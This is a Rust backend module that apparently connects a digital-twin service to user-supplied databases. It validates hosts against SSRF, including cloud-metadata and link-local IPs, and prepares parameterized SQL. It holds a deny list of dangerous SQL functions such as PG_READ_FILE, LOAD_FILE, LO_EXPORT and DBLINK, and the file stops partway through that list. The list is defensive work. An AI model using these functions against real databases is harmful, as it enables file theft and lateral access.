use std::{
    collections::{HashMap, HashSet},
    net::{IpAddr, Ipv4Addr, Ipv6Addr, SocketAddr},
    path::PathBuf,
    time::{Duration, Instant},
};

use axum::{extract::State, response::Response};
use base64::{Engine as _, engine::general_purpose::STANDARD as BASE64_STANDARD};
use digitaltwin_protocol::data_feed_generated as df_wire;
use flatbuffers::FlatBufferBuilder;
use http::{Method, Request, Uri};
use http_body_util::{BodyExt, Full};
use hyper::body::Bytes;
use mongodb::{
    Client as MongoClient,
    bson::{Bson, Document, doc},
    options::{
        ClientOptions as MongoClientOptions, Credential as MongoCredential, ServerAddress,
        Tls as MongoTls, TlsOptions as MongoTlsOptions,
    },
};
use rustls::pki_types::ServerName;
use serde_json::{Map, Number, Value};
use sqlx::{
    Column, Connection, Executor, Row, TypeInfo, ValueRef,
    mysql::{MySqlConnectOptions, MySqlConnection, MySqlRow, MySqlSslMode},
    postgres::{PgConnectOptions, PgConnection, PgRow, PgSslMode},
    sqlite::{SqliteConnectOptions, SqlitePoolOptions, SqliteRow},
};
use tiberius::{AuthMethod, Client as TdsClient, ColumnData, Config as TdsConfig, EncryptionLevel};
use tokio::net::TcpStream;
use tokio_util::compat::TokioAsyncWriteCompatExt;
use url::Url;
use uuid::Uuid;

use crate::{
    AppState,
    data_proxy::{
        AllowlistEntry, ParsedTable, connect_pinned_tcp, encode_dtdf_parsed_table, ip_in_cidr,
        is_forbidden_ip, send_http1, tls_connector,
    },
    error::ApiError,
    scene,
};

const DB_CONNECT_TIMEOUT: Duration = Duration::from_secs(10);
const DB_QUERY_TIMEOUT: Duration = Duration::from_secs(15);
const DNS_LOOKUP_TIMEOUT: Duration = Duration::from_secs(5);
const DEFAULT_MAX_ROWS: u32 = 1000;
const HARD_MAX_ROWS: u32 = 10_000;
const MAX_SQLITE_BYTES: usize = 10 * 1024 * 1024;
const SQLITE_MAGIC: &[u8; 16] = b"SQLite format 3\0";
const MAX_HTTP_DB_RESPONSE_BYTES: usize = 16 * 1024 * 1024;

#[derive(Clone, Debug)]
pub(crate) struct DataDbConfig {
    allowlist: Vec<AllowlistEntry>,
    allow_private: bool,
}

impl Default for DataDbConfig {
    fn default() -> Self {
        Self {
            allowlist: Vec::new(),
            allow_private: true,
        }
    }
}

impl DataDbConfig {
    pub(crate) fn from_env() -> Self {
        let db_raw = std::env::var("DATA_DB_ALLOWLIST").unwrap_or_default();
        let proxy_raw = std::env::var("DATA_PROXY_ALLOWLIST").unwrap_or_default();
        let combined = match (db_raw.trim().is_empty(), proxy_raw.trim().is_empty()) {
            (false, false) => format!("{db_raw},{proxy_raw}"),
            (false, true) => db_raw,
            (true, false) => proxy_raw,
            (true, true) => String::new(),
        };
        let allow_private = std::env::var("DATA_DB_ALLOW_PRIVATE").map_or(true, |val| {
            let norm = val.trim().to_ascii_lowercase();
            !matches!(norm.as_str(), "false" | "0" | "no")
        });
        Self::parse(&combined, allow_private)
    }

    pub(crate) fn parse(raw_allowlist: &str, allow_private: bool) -> Self {
        let mut allowlist = Vec::new();
        for item in raw_allowlist
            .split(',')
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            if let Some(entry) = AllowlistEntry::parse(item) {
                allowlist.push(entry);
            }
        }
        Self {
            allowlist,
            allow_private,
        }
    }

    fn is_host_allowed(&self, host: &str, port: u16) -> bool {
        let host_lower = host.trim_end_matches('.').to_ascii_lowercase();
        self.allowlist.iter().any(|entry| match entry {
            AllowlistEntry::HostPort {
                host: allowed_host,
                port: allowed_port,
            } => *allowed_port == port && allowed_host == &host_lower,
            AllowlistEntry::Host(allowed_host) => allowed_host == &host_lower,
            AllowlistEntry::Cidr { .. } => false,
        })
    }

    fn is_ip_allowed(&self, ip: IpAddr, port: u16) -> bool {
        self.allowlist.iter().any(|entry| match entry {
            AllowlistEntry::HostPort {
                host: allowed_host,
                port: allowed_port,
            } => *allowed_port == port && allowed_host.parse::<IpAddr>().ok() == Some(ip),
            AllowlistEntry::Host(allowed_host) => allowed_host.parse::<IpAddr>().ok() == Some(ip),
            AllowlistEntry::Cidr {
                network,
                prefix_len,
            } => ip_in_cidr(ip, *network, *prefix_len),
        })
    }

    pub(crate) async fn validate_and_resolve(
        &self,
        raw_host: &str,
        port: u16,
    ) -> Result<Vec<SocketAddr>, ApiError> {
        let host_trimmed = raw_host.trim();
        if host_trimmed.is_empty() {
            return Err(ApiError::Invalid("请输入数据库主机地址"));
        }
        if port == 0 {
            return Err(ApiError::Invalid("请输入有效端口号"));
        }
        let host_clean = host_trimmed.trim_matches(|c| c == '[' || c == ']');
        let host_lower = host_clean.trim_end_matches('.').to_ascii_lowercase();

        if !self.allow_private
            && !self.is_host_allowed(&host_lower, port)
            && (host_lower == "localhost"
                || host_lower.ends_with(".localhost")
                || host_lower.ends_with(".local")
                || host_lower.ends_with(".internal"))
        {
            return Err(ApiError::Forbidden("禁止访问本地或内网保留数据库域名"));
        }

        let addrs: Vec<SocketAddr> = if let Ok(ip) = host_clean.parse::<IpAddr>() {
            vec![SocketAddr::new(ip, port)]
        } else {
            let lookup = tokio::time::timeout(
                DNS_LOOKUP_TIMEOUT,
                tokio::net::lookup_host((host_clean, port)),
            )
            .await
            .map_err(|_| ApiError::GatewayTimeout("数据库主机域名解析超时"))?
            .map_err(|err| ApiError::BadGateway(format!("数据库主机域名解析失败: {err}")))?;
            let resolved: Vec<SocketAddr> = lookup.collect();
            if resolved.is_empty() {
                return Err(ApiError::BadGateway(
                    "数据库主机域名未返回任何 IP 地址".to_owned(),
                ));
            }
            resolved
        };

        for addr in &addrs {
            let ip = addr.ip();
            let explicitly_allowed =
                self.is_ip_allowed(ip, addr.port()) || self.is_host_allowed(&host_lower, port);
            if explicitly_allowed {
                continue;
            }
            if is_always_blocked_db_ip(ip) {
                return Err(ApiError::Forbidden(
                    "禁止访问元数据、链路本地或未指定 IP 地址",
                ));
            }
            if !self.allow_private && is_forbidden_ip(ip) {
                return Err(ApiError::Forbidden("禁止访问私网或回环数据库 IP 地址"));
            }
        }

        Ok(addrs)
    }
}

pub(crate) fn is_always_blocked_db_ip(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => is_always_blocked_db_ipv4(v4),
        IpAddr::V6(v6) => is_always_blocked_db_ipv6(v6),
    }
}

fn is_always_blocked_db_ipv4(v4: Ipv4Addr) -> bool {
    let octets = v4.octets();
    // 0.0.0.0/8 ("this network")
    if octets[0] == 0 {
        return true;
    }
    // 169.254.0.0/16 (link-local & cloud metadata 169.254.169.254)
    if octets[0] == 169 && octets[1] == 254 {
        return true;
    }
    // 224.0.0.0/4 (multicast) and 240.0.0.0/4 (reserved / broadcast)
    if octets[0] >= 224 {
        return true;
    }
    false
}

fn is_always_blocked_db_ipv6(v6: Ipv6Addr) -> bool {
    if v6.is_unspecified() {
        return true;
    }
    if let Some(mapped) = v6.to_ipv4_mapped() {
        return is_always_blocked_db_ipv4(mapped);
    }
    let segments = v6.segments();
    // IPv4-compatible IPv6 (::a.b.c.d), excluding loopback ::1
    if !v6.is_loopback() && segments[..6] == [0, 0, 0, 0, 0, 0] {
        let compat = Ipv4Addr::new(
            (segments[6] >> 8) as u8,
            segments[6] as u8,
            (segments[7] >> 8) as u8,
            segments[7] as u8,
        );
        return is_always_blocked_db_ipv4(compat);
    }
    // SIIT IPv4-translated (::ffff:0:0:0/96)
    if segments[..6] == [0, 0, 0, 0, 0xffff, 0] {
        let translated = Ipv4Addr::new(
            (segments[6] >> 8) as u8,
            segments[6] as u8,
            (segments[7] >> 8) as u8,
            segments[7] as u8,
        );
        return is_always_blocked_db_ipv4(translated);
    }
    // Teredo (2001:0000::/32)
    if segments[0] == 0x2001 && segments[1] == 0x0000 {
        return true;
    }
    // fe80::/10 (link-local) or AWS IMDSv2 fd00:ec2::254
    if (segments[0] & 0xffc0) == 0xfe80
        || v6 == Ipv6Addr::new(0xfd00, 0x0ec2, 0, 0, 0, 0, 0, 0x0254)
    {
        return true;
    }
    // ff00::/8 (multicast)
    if (segments[0] & 0xff00) == 0xff00 {
        return true;
    }
    // 64:ff9b::/96 & 64:ff9b:1::/48 (NAT64)
    if segments[0] == 0x0064
        && segments[1] == 0xff9b
        && ((segments[2..6] == [0, 0, 0, 0]) || segments[2] == 0x0001)
    {
        return true;
    }
    // 2002::/16 (6to4 embedded IPv4)
    if segments[0] == 0x2002 {
        let embedded = Ipv4Addr::new(
            (segments[1] >> 8) as u8,
            segments[1] as u8,
            (segments[2] >> 8) as u8,
            segments[2] as u8,
        );
        return is_always_blocked_db_ipv4(embedded);
    }
    false
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum DbKind {
    Mysql,
    Mssql,
    Postgres,
    Mongodb,
    Influxdb,
    Sqlite,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum DbQueryMode {
    Tables,
    Sql,
    Flux,
    Collection,
}

#[derive(Clone, Debug)]
pub(crate) struct DbTableInfo {
    pub(crate) name: String,
    pub(crate) kind: String,
}

#[derive(Clone, Debug, Default)]
pub(crate) struct DbConnectResult {
    pub(crate) ok: bool,
    pub(crate) databases: Vec<String>,
    pub(crate) schemas: Vec<String>,
    pub(crate) tables: Vec<DbTableInfo>,
    pub(crate) message: String,
}

#[derive(Clone, Debug)]
pub(crate) struct DbConnectParams {
    pub(crate) kind: DbKind,
    pub(crate) host: String,
    pub(crate) port: u16,
    pub(crate) username: String,
    pub(crate) password: String,
    pub(crate) database: String,
    pub(crate) schema: String,
    pub(crate) charset: String,
    pub(crate) ssl: bool,
    pub(crate) trust_server_certificate: bool,
    pub(crate) server_version: String,
    pub(crate) deployment: String,
    pub(crate) influx_version: String,
    pub(crate) org: String,
    pub(crate) token: String,
    pub(crate) sqlite_bytes: Vec<u8>,
}

#[derive(Clone, Debug)]
pub(crate) struct DbQueryParams {
    pub(crate) conn: DbConnectParams,
    pub(crate) mode: DbQueryMode,
    pub(crate) selected_tables: Vec<String>,
    pub(crate) sql: String,
    pub(crate) params: HashMap<String, String>,
    pub(crate) max_rows: u32,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum SqlDialect {
    Mysql,
    Sqlite,
    Postgres,
    Mssql,
    InfluxSql,
    HttpSql,
}

#[derive(Clone, Debug, PartialEq)]
pub(crate) enum SqlBindValue {
    Int(i64),
    Float(f64),
    Bool(bool),
    Text(String),
}

#[derive(Clone, Debug, PartialEq)]
pub(crate) struct PreparedSql {
    pub(crate) sql: String,
    pub(crate) bindings: Vec<SqlBindValue>,
}

fn parse_db_kind(kind: df_wire::DbKind) -> Result<DbKind, ApiError> {
    match kind {
        df_wire::DbKind::Mysql => Ok(DbKind::Mysql),
        df_wire::DbKind::Mssql => Ok(DbKind::Mssql),
        df_wire::DbKind::Postgres => Ok(DbKind::Postgres),
        df_wire::DbKind::Mongodb => Ok(DbKind::Mongodb),
        df_wire::DbKind::Influxdb => Ok(DbKind::Influxdb),
        df_wire::DbKind::Sqlite => Ok(DbKind::Sqlite),
        _ => Err(ApiError::Invalid("不支持的数据库类型")),
    }
}

fn parse_query_mode(mode: df_wire::DbQueryMode) -> DbQueryMode {
    match mode {
        df_wire::DbQueryMode::Sql => DbQueryMode::Sql,
        df_wire::DbQueryMode::Flux => DbQueryMode::Flux,
        df_wire::DbQueryMode::Collection => DbQueryMode::Collection,
        _ => DbQueryMode::Tables,
    }
}

fn default_port_for_kind(kind: DbKind) -> u16 {
    match kind {
        DbKind::Mysql => 3306,
        DbKind::Mssql => 1433,
        DbKind::Postgres => 5432,
        DbKind::Mongodb => 27017,
        DbKind::Influxdb => 8086,
        DbKind::Sqlite => 0,
    }
}

pub(crate) async fn connect(
    State(state): State<AppState>,
    bytes: Bytes,
) -> Result<Response, ApiError> {
    let req = decode_db_connect_request(&bytes)?;
    let res = execute_db_connect(&state.data_db, req).await?;
    Ok(scene::fb_response(encode_db_connect_response(&res)))
}

pub(crate) async fn query(
    State(state): State<AppState>,
    bytes: Bytes,
) -> Result<Response, ApiError> {
    let req = decode_db_query_request(&bytes)?;
    let (tables, elapsed_ms, warnings) = execute_db_query(&state.data_db, req).await?;
    Ok(scene::fb_response(encode_db_query_response(
        &tables, elapsed_ms, &warnings,
    )))
}

fn decode_db_connect_request(bytes: &[u8]) -> Result<DbConnectParams, ApiError> {
    if !crate::data_proxy::is_dtdf_envelope_bytes(bytes) {
        return Err(ApiError::Invalid(
            "数据库连接请求必须使用 DTDF FlatBuffers 格式",
        ));
    }
    let env = df_wire::root_as_data_feed_envelope_with_opts(&scene::dtdf_verifier_options(), bytes)
        .map_err(|err| ApiError::InvalidDetail(format!("DTDF 数据库连接请求无效: {err}")))?;
    if env.kind() != df_wire::DataFeedKind::DbConnectRequest {
        return Err(ApiError::Invalid("DTDF 消息类型必须为 DbConnectRequest"));
    }
    let req = env
        .db_connect_request()
        .ok_or(ApiError::Invalid("DTDF 请求缺少 db_connect_request"))?;
    let kind = parse_db_kind(req.kind())?;
    let port = if req.port() == 0 {
        default_port_for_kind(kind)
    } else {
        req.port()
    };
    let sqlite_bytes = req
        .sqlite_bytes()
        .map(|v| v.bytes().to_vec())
        .unwrap_or_default();

    Ok(DbConnectParams {
        kind,
        host: req.host().unwrap_or_default().to_owned(),
        port,
        username: req.username().unwrap_or_default().to_owned(),
        password: req.password().unwrap_or_default().to_owned(),
        database: req.database().unwrap_or_default().to_owned(),
        schema: req.schema().unwrap_or_default().to_owned(),
        charset: req.charset().unwrap_or_default().to_owned(),
        ssl: req.ssl(),
        trust_server_certificate: req.trust_server_certificate(),
        server_version: req.server_version().unwrap_or_default().to_owned(),
        deployment: req.deployment().unwrap_or_default().to_owned(),
        influx_version: req.influx_version().unwrap_or_default().to_owned(),
        org: req.org().unwrap_or_default().to_owned(),
        token: req.token().unwrap_or_default().to_owned(),
        sqlite_bytes,
    })
}

fn decode_db_query_request(bytes: &[u8]) -> Result<DbQueryParams, ApiError> {
    if !crate::data_proxy::is_dtdf_envelope_bytes(bytes) {
        return Err(ApiError::Invalid(
            "数据库查询请求必须使用 DTDF FlatBuffers 格式",
        ));
    }
    let env = df_wire::root_as_data_feed_envelope_with_opts(&scene::dtdf_verifier_options(), bytes)
        .map_err(|err| ApiError::InvalidDetail(format!("DTDF 数据库查询请求无效: {err}")))?;
    if env.kind() != df_wire::DataFeedKind::DbQueryRequest {
        return Err(ApiError::Invalid("DTDF 消息类型必须为 DbQueryRequest"));
    }
    let req = env
        .db_query_request()
        .ok_or(ApiError::Invalid("DTDF 请求缺少 db_query_request"))?;
    let kind = parse_db_kind(req.kind())?;
    let port = if req.port() == 0 {
        default_port_for_kind(kind)
    } else {
        req.port()
    };
    let selected_tables = req
        .selected_tables()
        .map(|list| list.iter().map(str::to_owned).collect())
        .unwrap_or_default();
    let mut params = HashMap::new();
    if let Some(entries) = req.params() {
        for entry in entries {
            params.insert(entry.name().to_owned(), entry.value().to_owned());
        }
    }
    let sqlite_bytes = req
        .sqlite_bytes()
        .map(|v| v.bytes().to_vec())
        .unwrap_or_default();
    let max_rows = if req.max_rows() == 0 {
        DEFAULT_MAX_ROWS
    } else {
        req.max_rows().min(HARD_MAX_ROWS)
    };

    Ok(DbQueryParams {
        conn: DbConnectParams {
            kind,
            host: req.host().unwrap_or_default().to_owned(),
            port,
            username: req.username().unwrap_or_default().to_owned(),
            password: req.password().unwrap_or_default().to_owned(),
            database: req.database().unwrap_or_default().to_owned(),
            schema: req.schema().unwrap_or_default().to_owned(),
            charset: req.charset().unwrap_or_default().to_owned(),
            ssl: req.ssl(),
            trust_server_certificate: req.trust_server_certificate(),
            server_version: req.server_version().unwrap_or_default().to_owned(),
            deployment: req.deployment().unwrap_or_default().to_owned(),
            influx_version: req.influx_version().unwrap_or_default().to_owned(),
            org: req.org().unwrap_or_default().to_owned(),
            token: req.token().unwrap_or_default().to_owned(),
            sqlite_bytes,
        },
        mode: parse_query_mode(req.mode()),
        selected_tables,
        sql: req.sql().unwrap_or_default().to_owned(),
        params,
        max_rows,
    })
}

pub(crate) fn encode_db_connect_response(res: &DbConnectResult) -> Vec<u8> {
    let mut fbb = FlatBufferBuilder::new();
    let dbs_offs: Vec<_> = res.databases.iter().map(|s| fbb.create_string(s)).collect();
    let databases = Some(fbb.create_vector(&dbs_offs));
    let schemas_offs: Vec<_> = res.schemas.iter().map(|s| fbb.create_string(s)).collect();
    let schemas = Some(fbb.create_vector(&schemas_offs));
    let tbl_offs: Vec<_> = res
        .tables
        .iter()
        .map(|t| {
            let name = fbb.create_string(&t.name);
            let kind = fbb.create_string(&t.kind);
            df_wire::DbTableInfo::create(
                &mut fbb,
                &df_wire::DbTableInfoArgs {
                    name: Some(name),
                    kind: Some(kind),
                },
            )
        })
        .collect();
    let tables = Some(fbb.create_vector(&tbl_offs));
    let message = Some(fbb.create_string(&res.message));

    let msg = df_wire::DbConnectResponse::create(
        &mut fbb,
        &df_wire::DbConnectResponseArgs {
            ok: res.ok,
            databases,
            schemas,
            tables,
            message,
        },
    );
    let env = df_wire::DataFeedEnvelope::create(
        &mut fbb,
        &df_wire::DataFeedEnvelopeArgs {
            kind: df_wire::DataFeedKind::DbConnectResponse,
            db_connect_response: Some(msg),
            ..Default::default()
        },
    );
    df_wire::finish_data_feed_envelope_buffer(&mut fbb, env);
    fbb.finished_data().to_vec()
}

pub(crate) fn encode_db_query_response(
    tables: &[ParsedTable],
    elapsed_ms: u64,
    warnings: &[String],
) -> Vec<u8> {
    let mut fbb = FlatBufferBuilder::new();
    let tbl_offs: Vec<_> = tables
        .iter()
        .map(|t| encode_dtdf_parsed_table(&mut fbb, t))
        .collect();
    let tables_vec = Some(fbb.create_vector(&tbl_offs));
    let warn_offs: Vec<_> = warnings.iter().map(|w| fbb.create_string(w)).collect();
    let warnings_vec = if warn_offs.is_empty() {
        None
    } else {
        Some(fbb.create_vector(&warn_offs))
    };

    let msg = df_wire::DbQueryResponse::create(
        &mut fbb,
        &df_wire::DbQueryResponseArgs {
            tables: tables_vec,
            elapsed_ms,
            warnings: warnings_vec,
        },
    );
    let env = df_wire::DataFeedEnvelope::create(
        &mut fbb,
        &df_wire::DataFeedEnvelopeArgs {
            kind: df_wire::DataFeedKind::DbQueryResponse,
            db_query_response: Some(msg),
            ..Default::default()
        },
    );
    df_wire::finish_data_feed_envelope_buffer(&mut fbb, env);
    fbb.finished_data().to_vec()
}

// =============================================================================
// Safe Parameterization & Read-Only SQL / Flux Guards
// =============================================================================

fn parse_scalar_bind_value(raw: &str) -> SqlBindValue {
    let trimmed = raw.trim();
    if trimmed.eq_ignore_ascii_case("true") {
        return SqlBindValue::Bool(true);
    }
    if trimmed.eq_ignore_ascii_case("false") {
        return SqlBindValue::Bool(false);
    }
    if let Ok(i) = trimmed.parse::<i64>() {
        return SqlBindValue::Int(i);
    }
    if let Ok(f) = trimmed.parse::<f64>()
        && f.is_finite()
    {
        return SqlBindValue::Float(f);
    }
    SqlBindValue::Text(raw.to_owned())
}

fn parse_placeholder(inner: &str) -> Option<(&str, &str)> {
    if inner.contains('\n') || inner.contains('\r') || inner.contains('{') {
        return None;
    }
    let (name, default) = inner.split_once(':')?;
    if name.is_empty() {
        // {:projectParam}
        if is_valid_param_name(default) {
            return Some((default, ""));
        }
        return None;
    }
    if is_valid_param_name(name) {
        return Some((name, default));
    }
    None
}

fn is_valid_param_name(s: &str) -> bool {
    let mut chars = s.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    (first.is_ascii_alphabetic() || first == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
}

fn resolve_param_value<'a>(
    params: &'a HashMap<String, String>,
    name: &str,
    default: &'a str,
) -> &'a str {
    params
        .get(name)
        .filter(|v| !v.is_empty())
        .map(String::as_str)
        .unwrap_or(default)
}

fn dialect_marker(dialect: SqlDialect, index: usize) -> String {
    match dialect {
        SqlDialect::Mysql | SqlDialect::Sqlite | SqlDialect::HttpSql => "?".to_owned(),
        SqlDialect::Postgres => format!("${index}"),
        SqlDialect::Mssql => format!("@P{index}"),
        SqlDialect::InfluxSql => format!("$p{index}"),
    }
}

fn is_pg_ident_start(b: u8) -> bool {
    b.is_ascii_alphabetic() || b == b'_' || !b.is_ascii()
}

fn is_pg_ident_cont(b: u8, allow_dollar: bool) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || !b.is_ascii() || (allow_dollar && b == b'$')
}

fn parse_pg_dollar_tag_end(bytes: &[u8], start: usize) -> Option<usize> {
    if bytes.get(start) != Some(&b'$') {
        return None;
    }
    let mut j = start + 1;
    if bytes.get(j) == Some(&b'$') {
        return Some(j + 1);
    }
    if !bytes.get(j).is_some_and(|b| is_pg_ident_start(*b)) {
        return None;
    }
    j += 1;
    while bytes.get(j).is_some_and(|b| is_pg_ident_cont(*b, false)) {
        j += 1;
    }
    if bytes.get(j) == Some(&b'$') {
        Some(j + 1)
    } else {
        None
    }
}

fn find_pg_dollar_quote_end(bytes: &[u8], start: usize) -> Result<Option<usize>, ApiError> {
    let Some(delim_end) = parse_pg_dollar_tag_end(bytes, start) else {
        return Ok(None);
    };
    let delim = &bytes[start..delim_end];
    let mut k = delim_end;
    while k + delim.len() <= bytes.len() {
        if bytes[k..].starts_with(delim) {
            return Ok(Some(k + delim.len()));
        }
        k += 1;
    }
    Err(ApiError::Invalid("PostgreSQL 美元引号字符串未闭合"))
}

fn is_pg_escape_string_start(bytes: &[u8], i: usize, dialect: SqlDialect) -> bool {
    dialect == SqlDialect::Postgres
        && (bytes[i] == b'E' || bytes[i] == b'e')
        && bytes.get(i + 1) == Some(&b'\'')
        && (i == 0
            || !(bytes[i - 1].is_ascii_alphanumeric()
                || bytes[i - 1] == b'_'
                || bytes[i - 1] == b'$'
                || !bytes[i - 1].is_ascii()))
}

fn is_sql_line_comment(bytes: &[u8], i: usize, dialect: SqlDialect) -> bool {
    let ch = bytes[i];
    if ch == b'-' && bytes.get(i + 1) == Some(&b'-') {
        return dialect != SqlDialect::Mysql
            || bytes
                .get(i + 2)
                .is_none_or(|b| b.is_ascii_whitespace() || b.is_ascii_control());
    }
    dialect == SqlDialect::Mysql && ch == b'#'
}

pub(crate) fn prepare_parameterized_sql(
    raw_sql: &str,
    params: &HashMap<String, String>,
    dialect: SqlDialect,
) -> Result<PreparedSql, ApiError> {
    let mut out = String::with_capacity(raw_sql.len());
    let mut bindings = Vec::new();
    let bytes = raw_sql.as_bytes();
    let mut i = 0usize;

    while i < bytes.len() {
        let ch = bytes[i];
        // Line comment -- ... (MySQL requires whitespace/control/EOF after --; or MySQL # ...)
        if is_sql_line_comment(bytes, i, dialect) {
            let start = i;
            i += if ch == b'#' { 1 } else { 2 };
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            if i < bytes.len() && bytes[i] == b'\n' {
                i += 1;
            }
            out.push_str(&raw_sql[start..i]);
            continue;
        }
        // Block comment /* ... */ (reject MySQL executable /*! ... */; nested in Postgres/MSSQL/InfluxSql)
        if ch == b'/' && bytes.get(i + 1) == Some(&b'*') {
            if bytes.get(i + 2) == Some(&b'!') {
                return Err(ApiError::Invalid("安全策略拒绝执行 MySQL 条件注释 SQL"));
            }
            let start = i;
            i += 2;
            let mut depth = 1usize;
            while i + 1 < bytes.len() {
                if matches!(
                    dialect,
                    SqlDialect::Postgres | SqlDialect::Mssql | SqlDialect::InfluxSql
                ) && bytes[i] == b'/'
                    && bytes[i + 1] == b'*'
                {
                    if bytes.get(i + 2) == Some(&b'!') {
                        return Err(ApiError::Invalid("安全策略拒绝执行 MySQL 条件注释 SQL"));
                    }
                    depth += 1;
                    i += 2;
                    continue;
                }
                if bytes[i] == b'*' && bytes[i + 1] == b'/' {
                    depth -= 1;
                    i += 2;
                    if depth == 0 {
                        break;
                    }
                    continue;
                }
                i += 1;
            }
            if depth != 0 {
                return Err(ApiError::Invalid("SQL 块注释未闭合"));
            }
            out.push_str(&raw_sql[start..i]);
            continue;
        }
        // PostgreSQL & InfluxDB v3 (DataFusion) dollar-quoted string literal $$...$$ / $tag$...$tag$
        if matches!(dialect, SqlDialect::Postgres | SqlDialect::InfluxSql)
            && ch == b'$'
            && let Some(end) = find_pg_dollar_quote_end(bytes, i)?
        {
            out.push_str(&raw_sql[i..end]);
            i = end;
            continue;
        }
        // Double-quoted, backtick, or bracket (MSSQL/SQLite) literals/identifiers
        if ch == b'"'
            || ch == b'`'
            || (ch == b'[' && matches!(dialect, SqlDialect::Mssql | SqlDialect::Sqlite))
        {
            let close = if ch == b'[' { b']' } else { ch };
            let allow_backslash_escape = ch == b'"' && dialect == SqlDialect::Mysql;
            let allow_doubled_close = close != b']' || dialect == SqlDialect::Mssql;
            let start = i;
            i += 1;
            let mut closed = false;
            while i < bytes.len() {
                if allow_backslash_escape
                    && bytes[i] == b'\\'
                    && i + 1 < bytes.len()
                    && let Some(c) = raw_sql[i + 1..].chars().next()
                {
                    i += 1 + c.len_utf8();
                    continue;
                }
                if bytes[i] == close {
                    if allow_doubled_close && bytes.get(i + 1) == Some(&close) {
                        i += 2;
                        continue;
                    }
                    i += 1;
                    closed = true;
                    break;
                }
                i += 1;
            }
            if !closed {
                return Err(ApiError::Invalid("SQL 标识符引号未闭合"));
            }
            out.push_str(&raw_sql[start..i]);
            continue;
        }
        // Single-quoted string literal '...' (or PostgreSQL E'...' escape string)
        let is_pg_escape = is_pg_escape_string_start(bytes, i, dialect);
        if ch == b'\'' || is_pg_escape {
            let lit_start = i;
            let allow_backslash_escape = dialect == SqlDialect::Mysql || is_pg_escape;
            i += if is_pg_escape { 2 } else { 1 };
            let mut literal_content = String::new();
            let mut has_placeholder = false;
            let mut closed = false;

            while i < bytes.len() {
                if bytes[i] == b'\\' && allow_backslash_escape && i + 1 < bytes.len() {
                    let next_char = raw_sql[i + 1..].chars().next();
                    if let Some(c) = next_char {
                        literal_content.push(c);
                        i += 1 + c.len_utf8();
                        continue;
                    }
                }
                if bytes[i] == b'\'' {
                    if bytes.get(i + 1) == Some(&b'\'') {
                        literal_content.push('\'');
                        i += 2;
                        continue;
                    }
                    i += 1;
                    closed = true;
                    break;
                }
                if bytes[i] == b'{'
                    && let Some(rel_end) = raw_sql[i + 1..].find('}')
                {
                    let inner = &raw_sql[i + 1..i + 1 + rel_end];
                    if let Some((name, default)) = parse_placeholder(inner) {
                        has_placeholder = true;
                        literal_content.push_str(resolve_param_value(params, name, default));
                        i = i + 1 + rel_end + 1;
                        continue;
                    }
                }
                let next_char = raw_sql[i..].chars().next();
                if let Some(c) = next_char {
                    literal_content.push(c);
                    i += c.len_utf8();
                } else {
                    break;
                }
            }
            if !closed {
                return Err(ApiError::Invalid("SQL 字符串引号未闭合"));
            }
            if has_placeholder {
                let marker = dialect_marker(dialect, bindings.len() + 1);
                out.push_str(&marker);
                bindings.push(SqlBindValue::Text(literal_content));
            } else {
                out.push_str(&raw_sql[lit_start..i]);
            }
            continue;
        }
        // Unquoted {param:default} or {:projectParam}
        if ch == b'{'
            && let Some(rel_end) = raw_sql[i + 1..].find('}')
        {
            let inner = &raw_sql[i + 1..i + 1 + rel_end];
            if let Some((name, default)) = parse_placeholder(inner) {
                let val_str = resolve_param_value(params, name, default);
                let marker = dialect_marker(dialect, bindings.len() + 1);
                out.push_str(&marker);
                bindings.push(parse_scalar_bind_value(val_str));
                i = i + 1 + rel_end + 1;
                continue;
            }
        }
        // PostgreSQL / InfluxSql unquoted identifiers can contain '$' after the first char (e.g. foo$a$)
        if matches!(dialect, SqlDialect::Postgres | SqlDialect::InfluxSql) && is_pg_ident_start(ch)
        {
            let start = i;
            i += 1;
            while i < bytes.len() && is_pg_ident_cont(bytes[i], true) {
                i += 1;
            }
            out.push_str(&raw_sql[start..i]);
            continue;
        }

        if let Some(c) = raw_sql[i..].chars().next() {
            out.push(c);
            i += c.len_utf8();
        } else {
            break;
        }
    }

    Ok(PreparedSql { sql: out, bindings })
}

#[derive(Clone, Debug, PartialEq, Eq)]
enum SqlToken {
    Word(String),
    QuotedIdent(String),
    Semicolon,
    LParen,
    Other,
}

fn is_blocked_sql_function(word: &str) -> bool {
    matches!(
        word,
        "SLEEP"
            | "BENCHMARK"
            | "LOAD_FILE"
            | "GET_LOCK"
            | "RELEASE_LOCK"
            | "RELEASE_ALL_LOCKS"
            | "IS_FREE_LOCK"
            | "IS_USED_LOCK"
            | "MASTER_POS_WAIT"
            | "SOURCE_POS_WAIT"
            | "PG_SLEEP"
            | "PG_SLEEP_FOR"
            | "PG_SLEEP_UNTIL"
            | "PG_READ_FILE"
            | "PG_READ_BINARY_FILE"
            | "PG_LS_DIR"
            | "PG_LS_LOGDIR"
            | "PG_LS_WALDIR"
            | "PG_LS_TMPDIR"
            | "PG_LS_ARCHIVE_STATUSDIR"
            | "PG_STAT_FILE"
            | "LO_IMPORT"
            | "LO_EXPORT"
            | "LO_GET"
            | "LO_PUT"
            | "LO_FROM_BYTEA"
            | "DBLINK"
            | "DBLINK_EXEC"
            | "DBLINK_CONNECT"
            | "DBLINK_CONNECT_U"
            | "DBLINK_SEND_QUERY"
            | "DBLINK_GET_RESULT"
            | "DBLINK_OPEN"
            | "PG_TERMINATE_BACKEND"
            | "PG_CANCEL_BACKEND"
            | "PG_RELOAD_CONF"
            | "PG_ROTATE_LOGFILE"
            | "PG_SWITCH_WAL"
            | "PG_ADVISORY_LOCK"
            | "PG_ADVISORY_LOCK_SHARED"
            | "PG_TRY_ADVISORY_LOCK"
            | "PG_TRY_ADVISORY_LOCK_SHARED"
            | "PG_ADVISORY_XACT_LOCK"
            | "PG_ADVISORY_XACT_LOCK_SHARED"
            | "PG_TRY_ADVISORY_XACT_LOCK"
            | "PG_TRY_ADVISORY_XACT_LOCK_SHARED"
            | "PG_ADVISORY_UNLOCK"
